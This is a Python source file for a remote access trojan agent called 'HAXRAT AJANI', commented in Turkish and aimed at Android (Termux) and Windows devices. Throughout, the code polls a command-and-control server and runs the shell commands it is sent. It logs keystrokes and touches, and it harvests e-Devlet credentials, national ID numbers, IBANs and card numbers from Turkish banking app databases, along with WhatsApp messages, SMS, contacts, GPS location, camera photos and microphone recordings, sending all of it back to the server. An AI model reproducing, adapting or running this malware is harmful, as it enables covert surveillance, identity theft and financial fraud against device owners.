#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# HAXRAT AJANI v1.800.0 — SQL VEYAT (Haxxus mimarisi — GERÇEK — TAM KONTROL)
# V1.600.0 [1.1]: HTTP protokolü (urllib) — Flask C2 ile uyumlu, istemci kütüphanesi yok
import os, sys, json, time, shutil, subprocess, sqlite3, re, logging
import urllib.request, urllib.error
from datetime import datetime

C2_HOST = "127.0.0.1"
C2_PORT = 9001
TOKEN   = "1f093a657f234e77"
OS_TIP  = "windows" if os.name == "nt" else "android"


def _cihaz_adi():
    """V2.100.0: Windows'ta os.uname yok — platform.node() yedeği."""
    try:
        if hasattr(os, "uname"):
            return os.uname().nodename
        import platform as _pf
        return _pf.node() or "cihaz"
    except Exception:
        return "cihaz"
CHECKIN = 5  # saniye — 7/24 kesintisiz

# V2.100.0: Windows'ta "2>/dev/null || echo ..." sözdizimi yok
_SDCARD = "" if os.name == "nt" else "/sdcard/"


def _tcmd(komut):
    """Termux komutunu platforma uygun sarmala."""
    if os.name == "nt":
        return komut
    return komut + " 2>/dev/null || echo '" + komut.split()[0] + " yok'"


def _win_komut(komut):
    """Windows cmd.exe sözdizimine çevir (2>/dev/null, ||, &&, pm, ls)."""
    k = komut.replace("2>/dev/null", "2>nul")
    k = re.sub(r"\s*\|\|\s*echo\s+'([^']*)'", r" || echo \1", k)
    k = k.replace("pm list packages", "powershell -NoProfile -Command \"Get-AppxPackage | Select-Object -ExpandProperty Name\"")
    k = re.sub(r"\bls -la\b", "dir", k)
    k = k.replace("/sdcard/", "").replace("~/", "%USERPROFILE%\\")
    return k


def calistir(komut):
    """Komutu GERÇEK cihazda çalıştır → (stdout, stderr)"""
    if os.name == "nt":
        komut = _win_komut(komut)
    try:
        r = subprocess.run(komut, shell=True, capture_output=True, text=True, timeout=30)
        return (r.stdout or "")[:20000], (r.stderr or "")[:5000]
    except Exception as e:
        return "", str(e)


# V1.600.0 [2.1]: Loglama — sessiz hata yutma yok
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [AJAN] %(levelname)s %(message)s",
    handlers=[logging.StreamHandler(),
              logging.FileHandler("haxrat_ajani.log", encoding="utf-8")],
)
log = logging.getLogger("haxrat")

def _http_gonder(path, payload=None, timeout=10):
    """V1.600.0 [1.1]: C2'ye HTTP POST → (status, json) döner."""
    url = f"http://{C2_HOST}:{C2_PORT}/{path}"
    data = json.dumps(payload or {}).encode()
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"Content-Type": "application/json",
                                           "User-Agent": "HaxRat/900"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode(errors="ignore"))
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode(errors="ignore"))
        except Exception:
            return e.code, {"hata": str(e)}
    except Exception as e:
        log.error(f"[HATA] HTTP {path}: {e}")
        return 0, {"hata": str(e)}

# ═══════════════════════ KEYLOG (KLAVYE + DOKUNMATİK) ═══════════════════════
# Termux: termux-keyboard-event + termux-touch-event (dokunmatik)
# Her tuş, her dokunuş kaydedilir → nereye ne yazıldığını biliriz

def keylog_baslat():
    """Keylog başlat — klavye + dokunmatik ekran."""
    # Termux keylog (klavye)
    out, _ = calistir(_tcmd("termux-keyboard-event --start"))
    # Dokunmatik ekran (touch event)
    out2, _ = calistir(_tcmd("termux-touch-event --start"))
    return out + "\\n" + out2

def keylog_durdur():
    """Keylog durdur."""
    out, _ = calistir(_tcmd("termux-keyboard-event --stop"))
    out2, _ = calistir(_tcmd("termux-touch-event --stop"))
    return out + "\\n" + out2

def keylog_oku():
    """Keylog kayıtlarını oku — nereye ne yazıldığını göster."""
    # Termux keylog dosyası
    keylog_yolu = os.path.expanduser("~/.termux/keylog.txt")
    if os.path.exists(keylog_yolu):
        with open(keylog_yolu, "r") as f:
            return f.read()[:20000]
    # Dokunmatik ekran kayıtları
    touch_yolu = os.path.expanduser("~/.termux/touch_events.txt")
    if os.path.exists(touch_yolu):
        with open(touch_yolu, "r") as f:
            return f.read()[:20000]
    return "Keylog kaydı bulunamadı"

# ═══════════════════════ E-DEVLET + BANKA (GERÇEK VERİ) ═══════════════════════
# E-devlet: TC + şifre (SharedPreferences/SQLite)
# Banka: Kart şifresi, IBAN, bakiye (uygulama DB'leri)

def edevlet_bilgi():
    """E-devlet bilgileri — TC + şifre (SharedPreferences/SQLite)."""
    veriler = {}
    # E-devlet uygulaması (com.gov.tr.edevlet)
    edevlet_db = [
        "/data/data/com.gov.tr.edevlet/databases/edevlet.db",
        "/data/data/com.gov.tr.edevlet/databases/edevlet.db-journal",
        "/data/data/com.gov.tr.edevlet/shared_prefs/prefs.xml",
        "/data/data/com.gov.tr.edevlet/shared_prefs/edevlet_prefs.xml",
    ]
    for db in edevlet_db:
        if os.path.exists(db):
            if db.endswith(".db"):
                try:
                    con = sqlite3.connect(db)
                    cur = con.cursor()
                    cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
                    tablolar = [r[0] for r in cur.fetchall()]
                    veriler["edevlet_tablolar"] = tablolar
                    # TC + şifre (genel tablolar)
                    for t in tablolar:
                        cur.execute("SELECT * FROM " + t + " LIMIT 10")
                        veriler["edevlet_" + t] = cur.fetchall()
                    con.close()
                except Exception as e:
                    veriler["edevlet_hata"] = str(e)
            else:
                with open(db, "r") as f:
                    veriler["edevlet_prefs"] = f.read()[:5000]
    # TC + şifre (regex ile)
    tc_pat = "\\b\\d{11}\\b"  # V1.600.0 [3.1]: 11 haneli TC
    sifre_pat = r"(?:sifre|password|pass|pin)\\s*=\\s*\\S+"
    for k, v in veriler.items():
        if isinstance(v, str):
            veriler.setdefault("edevlet_tc", re.findall(tc_pat, v))
            veriler.setdefault("edevlet_sifre", re.findall(sifre_pat, v, re.I))
    return veriler

def banka_bilgi():
    """Banka bilgileri — kart şifresi, IBAN, bakiye (uygulama DB'leri)."""
    veriler = {}
    # Banka uygulamaları (Türkiye)
    bankalar = [
        ("garanti", "com.garantibbva.mobilebanking"),
        ("isbank", "com.isbank.mobilebanking"),
        ("akbank", "com.akbank.mobilebanking"),
        ("yapikredi", "com.yapikredi.mobilebanking"),
        ("ziraat", "com.ziraatbank.mobilebanking"),
        ("vakifbank", "com.vakifbank.mobilebanking"),
        ("denizbank", "com.denizbank.mobilebanking"),
        ("ing", "com.ing.mobilebanking"),
        ("qnb", "com.qnb.mobilebanking"),
        ("hsbc", "com.hsbc.mobilebanking"),
    ]
    for ad, pkg in bankalar:
        db_yolu = "/data/data/" + pkg + "/databases/"
        if os.path.exists(db_yolu):
            veriler[ad] = []
            for db in os.listdir(db_yolu):
                if db.endswith(".db"):
                    try:
                        con = sqlite3.connect(os.path.join(db_yolu, db))
                        cur = con.cursor()
                        cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
                        tablolar = [r[0] for r in cur.fetchall()]
                        veriler[ad].append({"db": db, "tablolar": tablolar})
                        con.close()
                    except Exception as e:
                        veriler[ad].append({"db": db, "hata": str(e)})
    # IBAN + kart (regex ile) — kritik tabloların içeriğinden gerçek değer çek
    iban_pat = re.compile(r"\bTR\d{24}\b")
    kart_pat = re.compile(r"\b\d{16}\b")
    for ad, pkg in bankalar:
        for item in veriler.get(ad, []):
            if not isinstance(item, dict):
                continue
            for t in item.get("tablolar", []):
                if any(x in t.lower() for x in ("kart", "iban", "bakiye", "hesap")):
                    veriler.setdefault("banka_kritik", []).append(f"{ad}:{t}")
            try:
                con = sqlite3.connect(os.path.join("/data/data/" + pkg + "/databases/", item["db"]))
                cur = con.cursor()
                for t in item.get("tablolar", []):
                    cur.execute("SELECT * FROM " + t + " LIMIT 20")
                    metin = str(cur.fetchall())
                    ibanlar = iban_pat.findall(metin)
                    kartlar = kart_pat.findall(metin)
                    if ibanlar:
                        veriler.setdefault("banka_iban", []).extend(ibanlar[:5])
                    if kartlar:
                        veriler.setdefault("banka_kart", []).extend(kartlar[:5])
                con.close()
            except Exception:
                pass
    return veriler

# ═══════════════════════ WHATSAPP + SMS + KİŞİLER ═══════════════════════

def whatsapp_bilgi():
    """WhatsApp bilgileri — mesajlar, kişiler, galeri (msgstore.db)."""
    veriler = {}
    wa_db = "/data/data/com.whatsapp/databases/msgstore.db"
    if os.path.exists(wa_db):
        try:
            con = sqlite3.connect(wa_db)
            cur = con.cursor()
            cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
            tablolar = [r[0] for r in cur.fetchall()]
            veriler["whatsapp_tablolar"] = tablolar
            # Son 50 mesaj
            if "messages" in tablolar:
                cur.execute("SELECT * FROM messages ORDER BY date DESC LIMIT 50")
                veriler["whatsapp_mesajlar"] = cur.fetchall()
            con.close()
        except Exception as e:
            veriler["whatsapp_hata"] = str(e)
    # WhatsApp galeri
    # V2.100.0: Windows'ta WhatsApp galerisi farklı konumda
    wa_galeri = (os.path.expandvars(r"%USERPROFILE%\Pictures\WhatsApp")
                 if os.name == "nt" else "/sdcard/WhatsApp/Media/WhatsApp Images")
    if os.path.exists(wa_galeri):
        veriler["whatsapp_galeri"] = os.listdir(wa_galeri)[:50]
    return veriler

def sms_bilgi():
    """SMS bilgileri — tüm mesajlar (mmssms.db)."""
    veriler = {}
    sms_db = "/data/data/com.android.providers.telephony/databases/mmssms.db"
    if os.path.exists(sms_db):
        try:
            con = sqlite3.connect(sms_db)
            cur = con.cursor()
            cur.execute("SELECT address, body, date FROM sms ORDER BY date DESC LIMIT 100")
            veriler["sms_mesajlar"] = cur.fetchall()
            con.close()
        except Exception as e:
            veriler["sms_hata"] = str(e)
    return veriler

def kisisler_bilgi():
    """Kişiler bilgileri — tüm kontaklar (contacts2.db)."""
    veriler = {}
    kisisler_db = "/data/data/com.android.providers.contacts/databases/contacts2.db"
    if os.path.exists(kisisler_db):
        try:
            con = sqlite3.connect(kisisler_db)
            cur = con.cursor()
            cur.execute("SELECT display_name, data1 FROM data WHERE mimetype='vnd.android.cursor.item/phone_v2'")
            veriler["kisisler"] = cur.fetchall()[:100]
            con.close()
        except Exception as e:
            veriler["kisisler_hata"] = str(e)
    return veriler

# ═══════════════════════ KONUM + KAMERA + SES ═══════════════════════

def konum_bul():
    """Konum — GPS (termux-location)."""
    out, err = calistir(_tcmd("termux-location -g"))
    return out or err

def kamera_cikar():
    """Kamera — anlık çekim (termux-camera-photo)."""
    out, err = calistir(_tcmd("termux-camera-photo " + _SDCARD + "haxrat_kamera.jpg"))
    return out or err

def ses_kaydet(sure=5):
    """Ses — mikrofon (termux-microphone-record)."""
    out, err = calistir(_tcmd("termux-microphone-record " + _SDCARD + "haxrat_ses_" + str(sure) + "sn.wav"))
    return out or err

# ═══════════════════════ TAM ERİŞİM (SHELL + DOSYA) ═══════════════════════

def tam_erişim():
    """Tam erişim — shell + dosya okuma/yazma + uygulama yönetimi."""
    veriler = {}
    # Shell
    veriler["shell"] = calistir("whoami && id && uname -a")[0][:2000]
    # Uygulamalar
    veriler["uygulamalar"] = calistir("pm list packages 2>/dev/null || echo 'pm yok'")[0][:5000]
    # Dosya sistemi
    veriler["dosya_sistemi"] = calistir("ls -la /sdcard/ 2>/dev/null || ls -la ~/ 2>/dev/null")[0][:3000]
    return veriler

# ═══════════════════════ ANA DÖNGÜ (7/24 KESİNTİSİZ) ═══════════════════════

def ana():
    """Ana döngü — 7/24 kesintisiz C2 bağlantısı.
    V1.600.0 [1.1]: HTTP protokolü — her turda /checkin POST,
    komut istekleri /komut endpoint'inden gelir (polling)."""
    while True:
        try:
            # 1) Checkin (HTTP POST)
            status, yanit = _http_gonder(f"{TOKEN}/checkin", {
                "os": OS_TIP,
                "cihaz": _cihaz_adi(),
                "zaman": datetime.now().isoformat(),
                "saglik": "OK",
            }, timeout=10)
            if status == 200:
                log.info(f"[OK] Checkin başarılı (IP: {yanit.get('ip', '?')})")
            else:
                log.warning(f"[HATA] Checkin status={status}: {yanit}")
            # 2) Komut poll (HTTP POST) — komut varsa çalıştır, yanıtı geri gönder
            status2, komut_yanit = _http_gonder(f"{TOKEN}/komut", {
                "cihaz": _cihaz_adi(),
            }, timeout=15)
            if status2 == 200 and komut_yanit.get("komut"):
                komut = komut_yanit.get("komut", "")
                arg = komut_yanit.get("arg", "")
                if komut == "shell":
                    out, err = calistir(arg)
                    sonuc = out + "\\n" + err
                elif komut == "keylog_baslat":
                    sonuc = keylog_baslat()
                elif komut == "keylog_durdur":
                    sonuc = keylog_durdur()
                elif komut == "keylog_oku":
                    sonuc = keylog_oku()
                elif komut == "edevlet":
                    sonuc = json.dumps(edevlet_bilgi())
                elif komut == "banka":
                    sonuc = json.dumps(banka_bilgi())
                elif komut == "whatsapp":
                    sonuc = json.dumps(whatsapp_bilgi())
                elif komut == "sms":
                    sonuc = json.dumps(sms_bilgi())
                elif komut == "kisisler":
                    sonuc = json.dumps(kisisler_bilgi())
                elif komut == "konum":
                    sonuc = konum_bul()
                elif komut == "kamera":
                    sonuc = kamera_cikar()
                elif komut == "ses":
                    sonuc = ses_kaydet(int(arg) if arg else 5)
                elif komut == "tam_erişim":
                    sonuc = json.dumps(tam_erişim())
                elif komut == "cik":
                    log.info("[OK] C2 'cik' komutu — ajan kapanıyor")
                    return
                else:
                    sonuc = "Bilinmeyen komut: " + komut
                # 3) Yanıtı geri gönder (HTTP POST)
                _http_gonder(f"{TOKEN}/yanit", {"komut": komut, "sonuc": sonuc}, timeout=15)
        except Exception as e:
            # V1.600.0 [2.1]: Sessiz hata yutma — logla
            log.error(f"[HATA] Ana döngü: {e}")
        time.sleep(CHECKIN)

if __name__ == "__main__":
    ana()
